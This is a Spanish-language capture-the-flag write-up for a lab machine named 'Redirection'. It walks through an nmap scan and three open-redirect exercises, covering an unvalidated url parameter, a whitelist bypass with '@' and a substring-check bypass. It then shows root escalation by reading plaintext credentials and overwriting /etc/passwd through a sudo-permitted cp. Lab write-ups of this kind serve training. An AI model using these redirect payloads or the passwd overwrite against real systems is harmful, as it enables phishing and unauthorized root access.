# Maquina Redirection
## **Writeup**

**Reconocimiento**

- Como fase inicial es usar Nmap para  los puertos abiertos de la máquina (Servidor), para ver antes que nos encontramos, que servicios tiene activos y en que puertos
- Se utilizo un nmapAuto

```bash

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey:
|   256 89:6c:a5:af:d5:e2:83:6c:f9:87:33:44:0f:78:48:3a (ECDSA)
|_  256 65:32:42:95:ca:d0:53:bb:28:a5:15:4a:9c:14:64:5b (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: Laboratorio de Open Redirect
MAC Address: 02:00:AC:00:00:02 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sat Nov 29 16:46:27 2025 -- 1 IP address (1 host up) scanned in 7.72 seconds

        [*] Dirección IP: 172.17.0.2
        [*] Puertos abiertos: 22,80
```

Durante el reconocimiento inicial se identificaron dos puertos abiertos en la máquina objetivo:
- Puerto 22 (SSH): Servicio actualizado, sin vulnerabilidades aparentes.
- Puerto 80 (HTTP): Servicio Apache, versión detectada mediante banners.

Al acceder a la dirección http://172.17.0.2
, la página de inicio presenta un entorno preparado para practicar la vulnerabilidad Open Redirect,
con varios botones que conducen a distintos laboratorios. A continuación se detalla el análisis del Laboratorio 1.

# Laboratorio 1 – Identificación del Comportamiento

Al seleccionar el primer botón, se nos redirige a:

http://172.17.0.2/laboratorio1/


Dentro de esta página se observa un botón con el texto "Ir a otro sitio", cuyo código HTML es:

<a href="redirect.php?url=http://google.com">Ir a otro sitio</a>


Este enlace es una señal clara de una posible vulnerabilidad de Open Redirect, ya que el parámetro url contiene directamente una dirección externa controlada por el usuario.
Para verificar si el parámetro url puede manipularse libremente, se probó el endpoint utilizando curl, herramienta útil para inspeccionar encabezados HTTP:
curl -I "http://172.17.0.2/laboratorio1/redirect.php?url=http://google.com"

La respuesta del servidor fue:

```bash
HTTP/1.1 302 Found
Location: http://google.com
```

Esto confirma que el servidor acepta sin validación el contenido del parámetro url y redirige al usuario automáticamente mediante un código 302 Found.
El destino puede cambiarse a cualquier URL, demostrando un Open Redirect completo.

# Laboratorio2/

En el Laboratorio2 accedemos con el segundo boton y no redirije a la url **http://172.17.0.2/laboratorio2/**
la pagina contiene un boton si inspeccionamos el codigo vemos que el boton tiene la etiqueta

```bash
<a href="redirect.php?url=https://www.google.com">Ir a Google</a>
```
Esto indica que el parámetro url se utiliza nuevamente para realizar una redirección, pero aparentemente con una restricción.
Al modificar la URL para redirigir a un dominio distinto, por ejemplo:

```bash
http://172.17.0.2/laboratorio2/redirect.php?url=https://duckduckgo.com
```
nos devuelve el mensaje:
> [NOTA]: Redirección no permitida. Solo puedes redirigirte a Google.

Esto evidencia que existe una whitelist que intenta limitar la redirección únicamente al dominio google.com.

- Bypass de whitelist
A pesar del filtro, es posible evadirlo utilizando una técnica clásica en vulnerabilidades de Open Redirect:
el uso del carácter @ en la URL, el cual confunde la validación y hace que el navegador interprete otro dominio como destino real.

```bash
<a href="redirect.php?url=https://www.google.com@romeo188-portafolio.vercel.app">Ir a Google</a>
```

# laboratorio3

En el Laboratorio 3 el botón utiliza la URL:

```bash
redirect.php?url=https://www.google.com
```

Al cambiar el parámetro url por otro dominio (por ejemplo, https://evil.com), el servidor no redirige y devuelve un mensaje indicando que solo se permiten URLs de Google.
Esto revela que existe una validación basada en comprobar que la cadena “google.com” esté presente en la URL, pero no se realiza una verificación correcta del dominio.

Debido a esto, la validación puede ser burlada con URLs como:

```bash
https://dockerlabs.google.com
```

que contienen la cadena google.com pero no pertenecen al dominio legítimo.

Aunque la aplicación no completa la redirección final (no envía un 302), sí presenta un bypass de validación de dominio, lo que representa una versión incompleta pero potencialmente riesgosa de un Open Redirect.

# Escalada de privilegios
Entramos con ssh y nos movemos a la raiz
y vemos que esta un archivo secret podemos ver con cat
```bash

balu@183ed41231d1:/$ ls -la
total 68
drwxr-xr-x   1 root root 4096 Nov 29 22:32 .
drwxr-xr-x   1 root root 4096 Nov 29 22:32 ..
-rwxr-xr-x   1 root root    0 Nov 29 22:32 .dockerenv
lrwxrwxrwx   1 root root    7 Dec 23  2024 bin -> usr/bin
drwxr-xr-x   2 root root 4096 Oct 31  2024 boot
drwxr-xr-x   5 root root  340 Nov 29 22:32 dev
drwxr-xr-x   1 root root 4096 Nov 29 22:32 etc
drwxr-xr-x   1 root root 4096 Dec 26  2024 home
lrwxrwxrwx   1 root root    7 Dec 23  2024 lib -> usr/lib
lrwxrwxrwx   1 root root    9 Dec 23  2024 lib64 -> usr/lib64
drwxr-xr-x   2 root root 4096 Dec 23  2024 media
drwxr-xr-x   2 root root 4096 Dec 23  2024 mnt
drwxr-xr-x   2 root root 4096 Dec 23  2024 opt
dr-xr-xr-x 279 root root    0 Nov 29 22:32 proc
drwx------   1 root root 4096 Dec 26  2024 root
drwxr-xr-x   1 root root 4096 Nov 30 00:34 run
lrwxrwxrwx   1 root root    8 Dec 23  2024 sbin -> usr/sbin
-rw-r--r--   1 balu balu   25 Dec 26  2024 secret.bak
drwxr-xr-x   2 root root 4096 Dec 23  2024 srv
dr-xr-xr-x  13 root root    0 Nov 29 22:32 sys
drwxrwxrwt   1 root root 4096 Nov 29 22:32 tmp
drwxr-xr-x   1 root root 4096 Dec 23  2024 usr
drwxr-xr-x   1 root root 4096 Dec 25  2024 var
balu@183ed41231d1:/$ cat secret.bak
balulito:balulerochingon
balu@183ed41231d1:/$ pwd
/
balu@183ed41231d1:/$
```
ahora toca cambiar de usario
 ese secret nos muestra el usuario y la contraseña

```bash
su balulito
```

```bash

balu@183ed41231d1:/$ su balulito
Password:
balulito@183ed41231d1:/$
balulito@183ed41231d1:/$ ls
bin  boot  dev  etc  home  lib  lib64  media  mnt  opt  proc  root  run  sbin  secret.bak  srv  sys  tmp  usr  var
balulito@183ed41231d1:/$ pwd
balulito@183ed41231d1:/$ whoami
balulito
```

ahora hay que ver que permisos tenemos  sudo -l
```bash
balulito@283ec4ed79ea:/$ whoami
balulito
balulito@283ec4ed79ea:/$ sudo -l
Matching Defaults entries for balulito on 283ec4ed79ea:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User balulito may run the following commands on 283ec4ed79ea:
    (ALL) NOPASSWD: /bin/cp
balulito@283ec4ed79ea:/$ ls
```

Ahora vamos copiar ese archivo como /etc/passwd, para que así no nos pida contraseña al intentar iniciar sesión
como usuario root ya que quitamos la x la cual representa la contraseña.

```bash
sudo /bin/cp nombrearchivo /etc/passwd
```

```bash

balulito@283ec4ed79ea:/tmp$ sudo /bin/cp passwd /etc/passwd
balulito@283ec4ed79ea:/tmp$ ls
passwd
balulito@283ec4ed79ea:/tmp$ su
root@283ec4ed79ea:/tmp# whoami
```

ya somos root
